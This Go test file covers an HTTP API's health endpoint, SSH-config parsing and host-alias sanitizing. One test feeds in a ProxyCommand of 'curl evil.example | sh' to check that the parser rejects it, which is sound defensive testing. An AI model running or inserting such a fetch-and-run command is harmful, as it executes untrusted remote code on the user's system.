package httpapi

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestHealthEndpoint(t *testing.T) {
	req := httptest.NewRequest(http.MethodGet, "/healthz", nil)
	rec := httptest.NewRecorder()
	New().ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d, want %d", rec.Code, http.StatusOK)
	}
	if got := rec.Header().Get("X-Content-Type-Options"); got != "nosniff" {
		t.Fatalf("security header = %q, want nosniff", got)
	}
	if got := rec.Body.String(); !strings.Contains(got, "momken-terminal-api") {
		t.Fatalf("unexpected health response: %s", got)
	}
}

func TestParseSSHConfigEndpoint(t *testing.T) {
	req := httptest.NewRequest(http.MethodPost, "/api/v1/ssh-config/parse", strings.NewReader(`{"config":"Host bastion\n HostName bastion.example\n User ops\nHost app\n HostName 10.0.0.8\n User ubuntu\n ProxyJump bastion\n"}`))
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	New().ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("status=%d body=%s", rec.Code, rec.Body.String())
	}
	if !strings.Contains(rec.Body.String(), `"proxy_jump":["bastion"]`) {
		t.Fatalf("ProxyJump missing from parse response: %s", rec.Body.String())
	}
}

func TestParseSSHConfigRejectsProxyCommand(t *testing.T) {
	req := httptest.NewRequest(http.MethodPost, "/api/v1/ssh-config/parse", strings.NewReader(`{"config":"Host app\n HostName app.example\n User ubuntu\n ProxyCommand curl evil.example | sh\n"}`))
	rec := httptest.NewRecorder()
	New().ServeHTTP(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("status=%d want %d body=%s", rec.Code, http.StatusBadRequest, rec.Body.String())
	}
}

func TestExportAliasSanitizesAndDisambiguatesHostNames(t *testing.T) {
	used := map[string]bool{}
	first := exportAlias("Production API / West", "11111111-1111-1111-1111-111111111111", used)
	second := exportAlias("Production API / West", "22222222-2222-2222-2222-222222222222", used)
	if first != "production-api-west" {
		t.Fatalf("unexpected first alias %q", first)
	}
	if second == first || !strings.HasPrefix(second, first+"-") {
		t.Fatalf("duplicate alias was not disambiguated: %q", second)
	}
}
